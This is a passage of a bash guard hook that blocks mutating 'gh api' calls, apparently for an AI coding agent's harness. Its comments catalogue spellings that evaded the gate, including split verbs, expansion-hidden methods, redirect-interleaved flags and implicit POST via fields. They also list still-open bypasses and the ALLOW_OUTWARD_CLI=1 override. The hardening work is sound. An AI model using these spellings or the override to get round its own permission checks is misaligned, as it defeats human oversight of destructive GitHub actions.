  # placement that leaves `-X DELETE` intact (`>(cat)` binding to `-X` itself
  # correctly ALLOWS -- there the method really is the /dev/fd path, not DELETE,
  # which is also why row c9-nfd-bind is pinned ALLOW). That is a BOUNDED PROBE
  # of the forms someone thought to try, which is exactly what the four previous
  # "closed" claims also were. Do not upgrade it to closure.
  #
  # The honest next step, if a fifth extension is ever needed here, is a
  # tokenizer over zsh redirect syntax rather than yet another alternative.
  # (Do not put an ordinal here: this comment has already said "fourth" and
  # "fifth" while the real count was moving underneath it.) The whole
  # family is pinned in repro-outward-cli-corpus.sh (axis c9) -- the REQUIRED
  # check -- so a silent revert trips CI rather than a local test.
  #
  # Monotone -- but state the consumers exhaustively, because an UNNAMED consumer
  # of a widened value is the precise shape that produced this PR's CRITICAL.
  # There are THREE, not the two an earlier draft of this comment named:
  #   1. the mutating-method check below            -- deny-shaped
  #   2. the unreadable-method check below          -- deny-shaped
  #   3. the equality dedup at the CLAUSE_VANISHED / CLAUSE_BLIND assignments,
  #      which BLANKS a rendering whose clause equals DEEP's, after which
  #      `[ -n "$GH_API_CLAUSE" ] || continue` SKIPS it. That one can REMOVE a
  #      check, so "deny-shaped" is not an argument about it.
  # (3) is safe, and the reason is worth writing down rather than assuming: this
  # widening only ever EXTENDS a clause that was already being cut, and the
  # extension is a function of the same input text, so two renderings whose
  # clauses differed before cannot become equal after -- unequal prefixes stay
  # unequal when both are extended by their own suffixes. A rendering that was
  # previously checked therefore cannot newly collapse into DEEP and vanish.
  _GH_API_CUT="${_OUT_POS_PREFIX_W}gh${_OUT_GH_GLOBALS}${_OUT_SEP}api${_OUT_POS_SUFFIX}([^;&|]|&[0-9-]|&[<>]|[<>]&|&?[<>]+&?[|!])*"
  for _gh_api_r in "$WORDS_DEEP" "$WORDS_VANISHED" "$WORDS_VANISHED_BLIND" "$WORDS_UNCOMMENTED" "$WORDS_UNCOMMENTED_VANISHED" "$WORDS_HDC" "$WORDS_HDC_VANISHED" "$WORDS_UNESC"; do
    [ -n "$_gh_api_r" ] || continue
    _gh_api_cut_n=$(_out_grep_oi "$_gh_api_r" "$_GH_API_CUT" | wc -l | tr -d '[:space:]')
    for _gh_api_re in "$GH_API_RE" "$GH_API_RE_SEPSAFE"; do
      _gh_api_seen=$(_out_grep_oi "$_gh_api_r" "$_gh_api_re" | wc -l | tr -d '[:space:]')
      [ "${_gh_api_cut_n:-0}" -ge "${_gh_api_seen:-0}" ] || \
        deny "guard-outward-cli: more than one command-position 'gh api' occurrence — ambiguous, cannot verify each is read-only. Denying is the safe direction for a deny gate. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
    done
  done
  # $1 minus $2, line by line: each line of $2 cancels ONE equal line of $1. Pure bash -- the
  # corpus runs this hook with awk unavailable.
  _gh_api_minus() {
    local out="" rest="$2" a b kept found
    while IFS= read -r a; do
      [ -n "$a" ] || continue
      found=no; kept=""
      while IFS= read -r b; do
        [ -n "$b" ] || continue
        if [ "$found" = no ] && [ "$b" = "$a" ]; then found=yes; continue; fi
        kept="${kept}${b}
"
      done <<< "$rest"
      rest=$kept
      [ "$found" = yes ] || out="${out}${a}
"
    done <<< "$1"
    printf '%s' "$out"
  }
  GH_API_CLAUSE_DEEP=$(_out_grep_oi_own "$WORDS_DEEP" "$_GH_API_CUT")
  # ADDED 2026-09-05 (vanishing sigil, Task 7): the occurrence count above is
  # now a MAXIMUM across the renderings (seven since rows HQ), so it can be 1 because the VANISHED
  # rendering saw a split verb (`gh a${UNSET}pi ...`) that WORDS_DEEP cannot
  # see. In exactly that case the cut just above yields an EMPTY clause — and
  # this block ALLOWS by default on an empty clause (unlike the `gh pr merge`
  # CLAUSE, which denies by default), so the deny would fall straight through
  # and the raised count would buy nothing. Retry the identical cut on the
  # vanished rendering. This is the "widen the detector AND its consumers in
  # ONE change" rule that
  # docs/solutions/logic-errors/occurrence-ambiguity-guard-applied-selectively-not-uniformly-2026-08-17.md
  # exists for: GH_API_RE (via _out_max_count) and this cut are a
  # detector/consumer pair and must move together.
  #
  # FIXED 2026-09-06 (security review of PR #926, findings C2 and C3). This was
  # written as "deep, ELSE vanished", gated `if [ -z "$GH_API_CLAUSE" ]`, and
  # justified with "over-capture can only ever ADD a deny, the same argument the
  # WORDS_DEEP cut above already rests on". THAT TRANSFER IS INVALID and it cost
  # two live bypasses. cmd_words_deep APPENDS text, so a wider rendering really
  # can only add matches. cmd_words_vanished DELETES spans — and both checks
  # below trigger on the PRESENCE of a token in this clause (a method FLAG, then
  # either a `$`/backtick or a literal POST/PUT/PATCH/DELETE). Deleting text
  # DISARMS a presence check. Two distinct measured ALLOWs:
  #   C2  `gh a${UNSET}pi repos/o/r -X ${METHOD}` — the deep cut is empty (split
  #       verb) so the fallback ran, but the SAME deletion that rejoined `api`
  #       also deleted `${METHOD}`, erasing the very `$` the unreadable-method
  #       check keys on. Controls prove it is the COMBINATION: `gh api ... -X
  #       ${METHOD}` denies (the check works) and `gh a${UNSET}pi ... -X POST`
  #       denies (the cut works). Only together did they cancel.
  #   C3  `gh api repos/o/r -${UNSET}X POST` and `--met${UNSET}hod POST` — a
  #       LITERAL verb, so the deep cut was non-empty and the vanished cut never
  #       ran at all, even though it holds exactly `gh api repos/o/r -X POST`.
  #
  # THE RULE: a SUBTRACTIVE rendering is UNIONED IN, never SUBSTITUTED FOR, the
  # deep one — see gh_pr_clause_has_repo's own note, which fixes the same defect
  # at the --repo site. Both cuts are computed unconditionally and BOTH checks
  # below run against EACH, inside one loop. The loop is what keeps each check's
  # internal conjunction ("a method flag AND something unreadable") scoped to a
  # SINGLE rendering: newline-joining the two clauses into one string would let
  # the flag come from one rendering and the `$` from the other, denying on a
  # combination present in neither — the seam-forging hazard scan_renderings
  # documents. deny() exits, so no input can be denied twice.
  GH_API_CLAUSE_VANISHED=$(_out_grep_oi_own "$WORDS_VANISHED" "$_GH_API_CUT")
  GH_API_CLAUSE_VANISHED=$(_gh_api_minus "$GH_API_CLAUSE_VANISHED" "$GH_API_CLAUSE_DEEP")
  # The paren-BLIND vanishing rendering is a third cut for the same reason the
  # vanished one is a second: it is the only rendering that survives a `(` inside
  # a shell comment, where the paren-counting pass returns nothing at all. It is
  # span-derived exactly like the vanished cut, so it carries the same marker.
  # De-duplicated against BOTH earlier cuts so the common case still costs one pass.
  GH_API_CLAUSE_BLIND=$(_out_grep_oi_own "$WORDS_VANISHED_BLIND" "$_GH_API_CUT")
  GH_API_CLAUSE_BLIND=$(_gh_api_minus "$(_gh_api_minus "$GH_API_CLAUSE_BLIND" "$GH_API_CLAUSE_DEEP")" "$GH_API_CLAUSE_VANISHED")
  # The comment-blind rendering is a fourth cut (rows CB). It deletes comments, not
  # spans that may expand to something, so it is NOT span-derived: a clause in it
  # is read as literally as a deep one. De-duplicated against the three above.
  GH_API_CLAUSE_UNCOMMENTED=$(_out_grep_oi_own "$WORDS_UNCOMMENTED" "$_GH_API_CUT")
  GH_API_CLAUSE_UNCOMMENTED=$(_gh_api_minus "$(_gh_api_minus "$(_gh_api_minus "$GH_API_CLAUSE_UNCOMMENTED" \
    "$GH_API_CLAUSE_DEEP")" "$GH_API_CLAUSE_VANISHED")" "$GH_API_CLAUSE_BLIND")
  # Its vanishing twin is span-derived, so its clauses carry the same marker as the
  # vanished cut. De-duplicated against all four cuts above.
  GH_API_CLAUSE_UNCOMMENTED_VANISHED=$(_out_grep_oi_own "$WORDS_UNCOMMENTED_VANISHED" "$_GH_API_CUT")
  GH_API_CLAUSE_UNCOMMENTED_VANISHED=$(_gh_api_minus "$(_gh_api_minus "$(_gh_api_minus "$(_gh_api_minus \
    "$GH_API_CLAUSE_UNCOMMENTED_VANISHED" "$GH_API_CLAUSE_DEEP")" "$GH_API_CLAUSE_VANISHED")" \
    "$GH_API_CLAUSE_BLIND")" "$GH_API_CLAUSE_UNCOMMENTED")
  # The heredoc renderings (rows HQ): the deep one is literal, the vanished one span-derived,
  # like the pair above. Each is de-duplicated against every earlier cut at once (one line of
  # the joined list cancels one equal line, the same as cancelling each list in turn).
  _GH_API_CUTS_SO_FAR="$GH_API_CLAUSE_DEEP
$GH_API_CLAUSE_VANISHED
$GH_API_CLAUSE_BLIND
$GH_API_CLAUSE_UNCOMMENTED
$GH_API_CLAUSE_UNCOMMENTED_VANISHED"
  GH_API_CLAUSE_HDC=$(_out_grep_oi_own "$WORDS_HDC" "$_GH_API_CUT")
  GH_API_CLAUSE_HDC=$(_gh_api_minus "$GH_API_CLAUSE_HDC" "$_GH_API_CUTS_SO_FAR")
  GH_API_CLAUSE_HDC_VANISHED=$(_out_grep_oi_own "$WORDS_HDC_VANISHED" "$_GH_API_CUT")
  GH_API_CLAUSE_HDC_VANISHED=$(_gh_api_minus "$GH_API_CLAUSE_HDC_VANISHED" "$_GH_API_CUTS_SO_FAR
$GH_API_CLAUSE_HDC")
  # The unescaped rendering (rows BS): literal, de-duplicated against every cut above.
  GH_API_CLAUSE_UNESC=$(_out_grep_oi_own "$WORDS_UNESC" "$_GH_API_CUT")
  GH_API_CLAUSE_UNESC=$(_gh_api_minus "$GH_API_CLAUSE_UNESC" "$_GH_API_CUTS_SO_FAR
$GH_API_CLAUSE_HDC
$GH_API_CLAUSE_HDC_VANISHED")
  # The checks below run once per CLAUSE, every rendering's clauses in turn (a
  # vanished/blind clause the deep cut already holds was cancelled just above, so
  # the common case still costs one pass per occurrence). $GH_API_CLAUSE is the
  # loop variable; nothing after `done` reads it.
  #
  # $_GH_API_SPAN_DERIVED marks the vanished pass, and it is what actually
  # closes C2 — the union alone does NOT. C3's two spellings were "the guard
  # computed the answer and discarded it", which unioning fixes. C2 is a
  # different shape: for `gh a${UNSET}pi repos/o/r -X ${METHOD}`, NEITHER
  # rendering ever holds both halves of the evidence. The deep cut is empty
  # (the verb is split), and the one deletion that rejoins `api` in the vanished
  # cut ALSO deletes `${METHOD}`, so the surviving clause is a clean, literal
  # `gh api repos/o/r -X ` with no sigil left to find. Reading both renderings
  # and OR-ing still ALLOWS it.
  #
  # The resolution is that a clause which exists ONLY in the vanished rendering
  # is ITSELF the missing evidence: it could not have been reconstructed without
  # deleting an expansion from this command, so its text is unverifiable by
  # construction — precisely the condition the literal-`$` test exists to detect,
  # just detected structurally instead of by a surviving character. Gated on a
  # method flag exactly as the `$` test is, so the documented narrowing holds:
  # a split-verb READ (`gh a${UNSET}pi repos/o/r`, `--jq`, `--paginate`, a
  # dynamic route) has no method flag and stays allowed.
  # One line per clause, "no " / "yes " = span-derived. Read with a here-string, not a
  # pipe, so deny()'s exit leaves THIS shell.
  _GH_API_ITEMS=$(
    printf '%s\n' "$GH_API_CLAUSE_DEEP"     | sed -n 's/^\(..*\)$/no \1/p'
    printf '%s\n' "$GH_API_CLAUSE_VANISHED" | sed -n 's/^\(..*\)$/yes \1/p'
    printf '%s\n' "$GH_API_CLAUSE_BLIND"    | sed -n 's/^\(..*\)$/yes \1/p'
    printf '%s\n' "$GH_API_CLAUSE_UNCOMMENTED" | sed -n 's/^\(..*\)$/no \1/p'
    printf '%s\n' "$GH_API_CLAUSE_UNCOMMENTED_VANISHED" | sed -n 's/^\(..*\)$/yes \1/p'
    printf '%s\n' "$GH_API_CLAUSE_HDC" | sed -n 's/^\(..*\)$/no \1/p'
    printf '%s\n' "$GH_API_CLAUSE_HDC_VANISHED" | sed -n 's/^\(..*\)$/yes \1/p'
    printf '%s\n' "$GH_API_CLAUSE_UNESC" | sed -n 's/^\(..*\)$/no \1/p'
  )
  while IFS= read -r _GH_API_ITEM; do
  _GH_API_SPAN_DERIVED=${_GH_API_ITEM%% *}
  GH_API_CLAUSE=${_GH_API_ITEM#* }
  [ -n "$_GH_API_ITEM" ] && [ -n "$GH_API_CLAUSE" ] || continue
  # FIXED 2026-09-05 (C2): a method value that is not literal text (an
  # expansion or substitution, e.g. `-X ${x:-POST}`, `-X $METHOD`, `--method
  # $(printf PUT)`) never matches the literal POST/PUT/PATCH/DELETE text the
  # check below reads for, so it fell through UNDENIED. This block ALLOWS by
  # default (see the GH_API_CLAUSE= assignment's own comment: an empty or
  # unreadable clause is the opposite failure mode from the `gh pr merge`
  # CLAUSE, which DENIES by default) — so an unreadable method must be its
  # own EXPLICIT, unconditional
  # deny here, placed before the literal-value check ever runs, rather than an
  # extra alternative folded into that check's condition: a value that never
  # satisfies the literal match would otherwise still fall through to this
  # block's allow-by-default. Same "cannot verify -> deny" rule the `gh pr
  # merge` CLAUSE applies at its own `printf '%s' "$CLAUSE" | grep -qF '$'`
  # check above (this file's C1 neighbourhood) — ruled by the repository
  # owner, 2026-09-05: never evaluate the expansion to try to read its value;
  # unreadable means deny.
  #
  # NARROWED to co-occurrence with a method FLAG on purpose, not "any `$` or
  # backtick anywhere in GH_API_CLAUSE": a bare `$` in the clause is ordinary
  # and common with no method flag present at all — `gh api repos/$OWNER/$REPO`
  # (a dynamic route) and `gh api repos/o/r --jq '.[] | .name'` (a --jq
  # filter) are both routine read-only calls that must stay allowed. It is
  # the COMBINATION of "a method flag is present" and "something in this
  # clause is unreadable" that cannot be cleared: once a method flag exists,
  # its value is what decides whether the call mutates, and an unreadable
  # clause means that value cannot be confirmed literal.
  #
  # DESIGN CHOICE, accepted over-denial: the unreadability test below reads
  # the WHOLE clause, not just the -X/--method value's own token — matching
  # this file's existing `gh pr merge` CLAUSE precedent for the identical
  # shape (its own `printf '%s' "$CLAUSE" | grep -qF '$'` check, named a few
  # lines up in this same comment block). A real
  # `gh api repos/o/r -X GET -f note=$SOMETHING` (a literal GET, an unrelated
  # `$` elsewhere in the same clause) also denies
  # under this choice. Re-deriving the value's own token boundary a SECOND
  # time (glued -XPOST vs spaced -X POST vs `=`-joined --method=POST) in a
  # DIFFERENT regex than the literal-value check below already uses would
  # narrow this, but a boundary bug in that second derivation would silently
  # reopen exactly the gap this fix closes — and reasoning harder about the
  # expansion's shape is the mechanism the 2026-09-05 ruling forbids.
  # Measured against this repo's OWN `gh api` usage
  # (scripts/todo-automerge-guard.sh, .claude/skills/land/SKILL.md): neither
  # passes -X/--method at all, so this over-denial has no production surface
  # today. Checked against a false-positive corpus of read-only/benign gh api
  # idioms with no method flag at all — a bare read, --paginate, --jq, a -f
  # field on an explicit GET, a -H header — every one of which this
  # co-occurrence gate leaves untouched; pinned in test-guard-outward-cli.sh's
  # own "C2" assertion block.
  #
  # Flag detection stays case-SENSITIVE (`-X`, `--method`), matching the
  # policy the `_GH_API_M`-consuming mutating-method value check states for
  # itself (the `-x`/`- post` collision, review 2026-08-16) — a
  # case-insensitive `-x` would match the
  # alphanumeric placeholder cmd_words can insert for an unrelated quoted
  # value. A non-word trailing boundary (`[^-A-Za-z0-9]` or end-of-string)
  # after each flag spelling rejects an unrelated longer flag sharing the same
  # prefix (`--methodology`) while still admitting every real spelling this
  # check must catch: a space or `=` after either flag, and a glued `$`
  # immediately after `-X` (`-X${x:-POST}`, `-X$METHOD` — `$` is not in
  # `[A-Za-z0-9-]`, so the boundary is satisfied without a space).
  # FIXED 2026-09-05 (still C2, a second unreadable-value spelling found by
  # constructing the legacy command-substitution form): the `$` test alone
  # missed a backtick command substitution supplying the method
  # (`-X \`printf POST\``) — WORDS_DEEP keeps a NON-empty backtick pair's
  # literal text intact (unlike an EMPTY backtick pair, which vanishes and
  # fuses the surrounding text — that is what "mid-backtick" a few checks
  # above in this file exploits, a DIFFERENT mechanism), so no `$` character
  # is ever present and this check's own `$`-only test fell through UNDENIED.
  # Confirmed a live, silent ALLOW at HEAD 9c9ba75b (predates this task).
  # Same ruling as the `$` case: a backtick substitution is exactly as
  # unreadable as a `$` one, so it denies the same way — reading FOR a
  # second character class, not trying to read WHAT is inside either one.
  if grep -Eq '(^|[[:space:]])(-X|--method)([^-A-Za-z0-9]|$)' <<< "$GH_API_CLAUSE" \
     && { [ "$_GH_API_SPAN_DERIVED" = yes ] \
          || grep -qE '[$`]' <<< "$GH_API_CLAUSE"; }; then
    deny "guard-outward-cli: command-position 'gh api' with a method flag (-X/--method) whose value is not literal text (an expansion or substitution, or a clause only readable after deleting one) cannot be verified read-only — denying, the same 'cannot verify -> deny' rule the 'gh pr merge' --auto check applies. Read-only 'gh api' with no -X/--method is unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  # Matches BOTH the spaced/`=` form (-X POST, -X=POST, --method POST,
  # --method=POST) AND the glued short-flag form (-XPOST — the common
  # curl-style spelling; found bypassing a separator-only pattern in review
  # round 2), case-insensitively.
  # The FLAG is matched case-SENSITIVELY (`-X`, `--method`) and only the VALUE
  # case-insensitively, per this file's stated flag-detection policy. A blanket
  # `grep -Eqi` made `-X` also match `-x`, which collides with the alphanumeric
  # placeholder cmd_words inserts: `gh api repos/o/r -f "- post"` rendered as
  # `-xpost` and falsely denied (review, 2026-08-16). `-X post` is a real
  # spelling, so the value must stay case-insensitive.
  _GH_API_M='([Pp][Oo][Ss][Tt]|[Pp][Uu][Tt]|[Pp][Aa][Tt][Cc][Hh]|[Dd][Ee][Ll][Ee][Tt][Ee])'
  # gh's IMPLICIT POST, modelled from the CLI's own source rather than from its help text.
  # cli/cli pkg/cmd/api/api.go:329-330:
  #     if !opts.RequestMethodPassed && (len(params) > 0 || opts.RequestInputFile != "") {
  #         method = "POST"
  #     }
  # `params` is the field parameters (-f/--raw-field, -F/--field) and RequestInputFile is
  # `--input` (api.go:301). So a field or an input file, with NO method flag anywhere, is a
  # POST -- the same mutating surface the explicit arm below denies, reached without ever
  # naming a method. Seven spellings measured ALLOW before this arm existed.
  #
  # BOTH HALVES OF THE CONDITION ARE LOAD-BEARING. `-X GET ... -f a=b` is a GET in gh
  # (RequestMethodPassed is true, so the implicit switch never fires), and denying it would
  # deny a READ -- the failure that gets a guard switched off. The arm is therefore anchored
  # on the ABSENCE of a method token, exactly as gh anchors on !RequestMethodPassed, not on
  # the presence of fields alone.
  # DOCUMENTED RESIDUALS of this arm, named rather than discovered later:
  #   * AN UNREADABLE FIELD FLAG has no "cannot verify -> deny" mirror. The sibling arm denies an
  #     unreadable METHOD value on the 2026-09-05 ruling, but an unreadable FIELD flag is
  #     ALLOW here -- e.g. `gh api $(cat flagfile) k=v <merge endpoint>`, measured ALLOW
  #     2026-09-18. THE EXAMPLE MATTERS: this comment previously used `$(printf -- -f)`,
  #     which DENIES, because the literal source text carries the substring ` -f` and
  #     satisfies the field pattern by accident -- the guard never resolved the
  #     substitution. A reader testing that example to confirm the gap would have seen
  #     DENY and concluded there was no gap. The residual is real; only the illustration
  #     was self-defeating (review, 2026-09-18). A blanket `$`-in-clause deny is not
  #     available -- `gh api
  #     repos/$OWNER/$REPO` must stay allowed, as this block's own comment says -- so the
  #     tractable form is a co-occurrence rule: a bare `key=value` positional beside an
  #     unreadable token, with no method flag, is the same implicit POST. Not built here.
  #   * `gh api graphql -f query='mutation {...}'` is a GENUINE merge that carries neither a
  #     path nor a method flag, so it is a different SHAPE than this arm parses. This change
  #     NARROWS it (the outward guard now denies the bare form) but with the documented inline
  #     bypass in front, both guards allow it. Pre-existing; see merge-review-guard.sh's own
  #     note proposing a graphql-mutation-body detector.
  #     AND THE OTHER DIRECTION, WHICH THE SENTENCE ABOVE DID NOT COVER: this arm has no endpoint
  #     discriminator, so it denies every graphql READ as well -- a bare viewer/login query and
  #     friends measured main ALLOW / here DENY (review, 2026-09-18). That is an OVER-denial
  #     against main, in the safe direction but real, and the reason line's stated escape does not
  #     rescue it: graphql's transport is always POST, so there is no explicit-read spelling of a
  #     graphql call and the only route is the bypass. The reason line now says so.
  #     Left as-is deliberately: exempting a graphql endpoint whose fields carry no `mutation`
  #     keyword is new predicate logic in a fail-closed gate, and nothing in this repo issues a
  #     graphql read today (swept 2026-09-18: the only mention in the tree is prose in a todo).
  #   * A METHOD-SHAPED TOKEN IN ANOTHER FLAG'S VALUE SLOT disarms the negated conjunct, because
  #     it genuinely reaches argv: a field flag followed by `--template -X` measured ALLOW on
  #     both guards, while the same carrier holding an ordinary value denied -- so the decoy
  #     token is what flips the verdict. Stripping text that never reaches argv (the fix below)
  #     cannot touch a token that does, so this stays OPEN; closing it needs the flag-arity
  #     table this guard does not have. Carriers graded 2026-09-22: `--template`/`-t` and
  #     `-p`/`--preview` are CONFIDENT (pflag takes the next argument as the value with no
  #     leading-dash check, and the value is consumed only after the response returns);
  #     `--jq`/`-q` additionally assume the filter runs after the request is issued and are
  #     UNVERIFIED against api.go. Pinned KNOWN-WRONG in test-guard-outward-cli.sh beside its
  #     control. Filed under
  #     todos/archive/P1-2026-09-18-trailing-comment-disarms-grant-shaped-negated-predicates.md.
  #   * NON-ARGV TEXT -- CLOSED 2026-09-22 FOR THE NEGATED CONJUNCT ONLY. The clause this arm
  #     reads keeps an unquoted trailing comment and every redirect OPERAND, neither of which
  #     reaches argv, so `-f k=v # -X GET` and `-f k=v > -X` made the negated conjunct false and
  #     the arm stood down (measured ALLOW on both guards at 8ff7cfd2; the benign-comment
  #     control denied). The negated conjunct now reads `_GH_API_ARGV`, the clause with the
  #     comment cut and `_CMD_REDIR` operands blanked. The POSITIVE conjuncts -- the field test
  #     here and the mutating-method literal arm above -- deliberately still read the FULL
  #     clause, comment text included: `-f k=v -X GET # -X POST` denies, an accepted over-denial
  #     in the restrictive direction, because cutting a positive conjunct is the one edit that
  #     can turn a deny into an allow. Relative to main this change can therefore only ADD
  #     denials, and the reason is narrower than "removing text cannot invent a token": the cut
  #     removes a SUFFIX at a space and the blank replaces a WORD-INITIAL match with a space, so
  #     neither can alter the token before it, and comment text could already supply a field.
  #     The blank has to be ANCHORED for that to hold. `_CMD_REDIR` opens with an optional
  #     fd-digit prefix -- right for the ADDITIVE presence checks it was written for, wrong for
  #     a SUBTRACTIVE use: unanchored, it ate the trailing digit of `--method2>x` together with
  #     the operator and manufactured `--method `, which satisfies the method closer -- a
  #     main-DENY -> head-ALLOW regression caught in review (non-executable, since gh has no
  #     such flag, but a regression all the same). The anchor's cost: an operator GLUED to the
  #     preceding word with a SPACED operand (`-f k=v> -X`) is not blanked and stays the ALLOW
  #     it is on main -- pinned KNOWN-WRONG in test-guard-outward-cli.sh. An UNCUTTABLE comment
  #     (a `#` inside a substitution that also carries a later `-X GET`) truncates the argv view
  #     and DENIES -- cannot verify -> deny, the same 2026-09-05 ruling the unreadable-method
  #     arm applies.
  #   * THE FIELD-FLAG CLOSER -- CLOSED 2026-09-22. `_GH_API_FIELD` closed its three long flags on
  #     a hand-spelled `([[:space:]]|=|$)`, so a redirect glued to the flag (`--field>o k=v`) put
  #     `>` where that class expected whitespace and the arm stood down with no decoy token at
  #     all, argv identical to the spaced form. It now closes on `${_OUT_POS_SUFFIX}` plus `=`
  #     (the glued-value spelling). The structural lint at the end of test-guard-outward-cli.sh
  #     was blind to the `|=|` variant and reported PASS on this line; it was widened FIRST and
  #     watched go red here before the closer was changed.
  _GH_API_FIELD="(^|[[:space:]])(-[fF]|(--field|--raw-field|--input)(=|${_OUT_POS_SUFFIX}))"
  _GH_API_ANYMETHOD='(^|[[:space:]])(-X|--method([^-A-Za-z0-9]|$))'
  # THE NEGATED CONJUNCT READS ARGV, NOT THE CLAUSE (see the NON-ARGV TEXT residual above). A
  # comment starts at an unquoted word start, and cmd_words has already rendered a QUOTED `#`
  # as the placeholder, so `[[:space:]]#` is the comment boundary of this rendering. Redirect
  # operands are blanked with the SAME `_CMD_REDIR` grammar `_OUT_SEP` is built from, never a
  # hand-spelled one, ANCHORED at a word start so the blank can never alter the token before it
  # (the residual above records the `--method2>x` regression an unanchored blank produced).
  # merge-review-guard.sh carries this pipeline byte-for-byte for `MRG_API_ARGV`.
  _GH_API_ARGV=$(printf '%s' "$GH_API_CLAUSE" | sed -E 's/[[:space:]]#.*$//')
  [ -n "${_CMD_REDIR:-}" ] && _GH_API_ARGV=$(printf '%s' "$_GH_API_ARGV" | sed -E "s/(^|[[:space:]])${_CMD_REDIR}/\1 /g")
  if [ -n "$GH_API_CLAUSE" ] && grep -Eq "$_GH_API_FIELD" <<< "$GH_API_CLAUSE" \
     && ! grep -Eq "$_GH_API_ANYMETHOD" <<< "$_GH_API_ARGV"; then
    deny "guard-outward-cli: command-position 'gh api' with a field parameter (-f/-F/--field/--raw-field) or --input and NO -X/--method flag is a POST, not a GET — gh's own api.go sets method=POST whenever a method was not passed and any parameter or input file is present, so this reaches the same arbitrary-mutation surface as an explicit -X POST (including a PR merge). An explicit read (-X GET/--method GET) with the same parameters is unaffected -- EXCEPT for 'gh api graphql', whose transport is always POST, so there is no explicit-read spelling of it and a graphql READ is denied here too; its only route is the bypass. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  # FIXED 2026-09-05 (found by this task's own mandated finding-A
  # co-occurrence test; distinct from the unreadable-method check on
  # GH_API_CLAUSE — the value here is fully literal, no `$`/backtick
  # involved): the trailing boundary after the method literal was hardcoded
  # to `([[:space:]]|$)`, so a literal method glued directly to a trailing
  # redirect — `gh api repos/o/r -X POST>/dev/null` — never matched: the
  # character right after "POST" is `>`, neither whitespace nor
  # end-of-string. Real bash still tokenizes "POST" as its own complete argv
  # word (a redirect operator terminates a word without needing whitespace);
  # gh genuinely receives `-X POST`. Confirmed a live, silent ALLOW at HEAD
  # 9c9ba75b (pre-Task-5). Reusing `${_OUT_POS_SUFFIX}` here (rather than
  # inventing a second closer class) is the same fix `GH_API_RE`'s own
  # `${_OUT_POS_SUFFIX}` already gives the VERB's own trailing boundary —
  # this hardcoded copy was simply never migrated to it. This is a
  # closer-position ASSERTION inside a boolean `grep -Eq`, not a CAPTURE
  # bound, so the round-2 CRITICAL (a wide capture-bounding branch 1
  # truncating a CLAUSE before a later `$`) does not apply here — nothing here
  # shortens what GH_API_CLAUSE itself captures. Safe to widen: this whole
  # check is DENY-shaped (see the GH_API_CLAUSE= assignment's own comment),
  # so a broader boundary can only ever ADD a deny. Two-sided regression
  # test: test-guard-outward-cli.sh's "CO-OCCURRENCE ... glued to a trailing
  # redirect (same regression guard, finding A axis)" row.
  # The `[ -n "$GH_API_CLAUSE" ]` conjunct is now redundant — the enclosing loop
  # already `continue`s on an empty clause, so this is always true here. Kept
  # rather than removed (code review, 2026-09-06): it predates the loop, it
  # costs nothing, and it keeps this check independently correct if it is ever
  # lifted back out of the loop. Noted so the next reader does not have to work
  # out whether it is load-bearing. The sibling unreadable-method check above
  # carries no such guard, for the same reason.
  # THE FLAG->VALUE SEPARATOR TAKES THE ABSORBER (2026-09-07, security review).
  # This separator was hand-spelled `([[:space:]]+|=)` and lagged the 2026-09-07
  # interior-redirect widening, leaving a live bypass:
  #
  #   gh api repos/o/r -X DELETE        -> DENY
  #   gh api repos/o/r -X 2>&1 DELETE   -> ALLOWED
  #
  # Identical real argv (`gh api repos/o/r -X DELETE`, argv-stub confirmed) --
  # arbitrary destructive GitHub REST with the user's PAT. `--method 2>&1 POST`
  # was live the same way. Deny-shaped, so widening is monotone: `$_OUT_SEP`
  # reduces to `[[:space:]]+` at zero iterations, so `(${_OUT_SEP}|=)` matches a
  # strict superset of `([[:space:]]+|=)`. Only the SEPARATOR widens -- the
  # method class and the closer are untouched -- so the only reachable change is
  # a command that already carried a mutating method starting to deny.
  # NOTE the block above already migrated the CLOSER to ${_OUT_POS_SUFFIX} on
  # 2026-09-05; the SEPARATOR is what was missed. Third instance of the same
  # "a hand-spelled class lagged a widening" defect this file keeps paying for.
  if [ -n "$GH_API_CLAUSE" ] && grep -Eq "(^|[[:space:]])(-X${_GH_API_M}${_OUT_POS_SUFFIX}|(-X|--method)(${_OUT_SEP}|=)${_GH_API_M}${_OUT_POS_SUFFIX})" <<< "$GH_API_CLAUSE"; then
    deny "guard-outward-cli: command-position 'gh api' with a mutating HTTP method (-X/--method POST/PUT/PATCH/DELETE, spaced/=/glued) can invoke an arbitrary GitHub REST mutation — including a PR merge via a different subcommand than the dedicated 'gh pr merge' check above. Read-only 'gh api' (GET, the default with no -X/--method) is unaffected. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  done <<< "$_GH_API_ITEMS"
fi

# --- launcher-family / path-qualified invocation (all gated binaries) -------
# todos/archive/P1-2026-09-13-launcher-family-and-absolute-path-defeat-the-outward-cli-guard.md.
# Every check above anchors on the LITERAL binary word in command position.
# `npx eas update`, `npm exec eas update`, `bunx railway up`,
# `/opt/homebrew/bin/eas update` and `./node_modules/.bin/eas update` all
# reach the real CLI (see the todo's Summary for why npm's own resolution
# never consults PATH) but were invisible to every pattern above, because
# none of them puts the gated binary in the boundary positions
# `_OUT_POS_PREFIX` recognizes. This section is a SEPARATE, additive layer
# using `_OUT_POS_PREFIX_LP` (defined next to `_OUT_POS_PREFIX` above — see
# its own header comment for why it is a new constant rather than a widening
# of the existing one). It changes no existing regex, occurrence count,
# clause-cut, or exclusion above, and can only ever ADD a deny:
# `_OUT_POS_PREFIX_LP` MUST match one of the 12 launcher forms or a path
# segment — grammar no check above recognizes at all — so it can never match
# a bare-command-position shape the checks above already handle.
#
# PACKAGE SPELLING (`eas-cli`, `@railway/cli`): `npm exec`/`npx` resolve a
# package NAME, not necessarily the binary name — `eas-cli`'s own
# `package.json` declares `bin: {"eas": "./bin/run"}`, so `npx eas-cli update`
# reaches the identical real CLI as `npx eas update`. Gating only the bin
# spelling on the launcher axis leaves this open (measured pre-fix: both
# ALLOW). Checked for a `gh` npm-package equivalent: this repo's
# package.json/package-lock.json carry no `eas-cli`/`@railway/cli`/`gh`-named
# dependency (checked offline — grep, no network lookup), and there is no
# canonical npm-distributed package providing a `gh` binary (the real GitHub
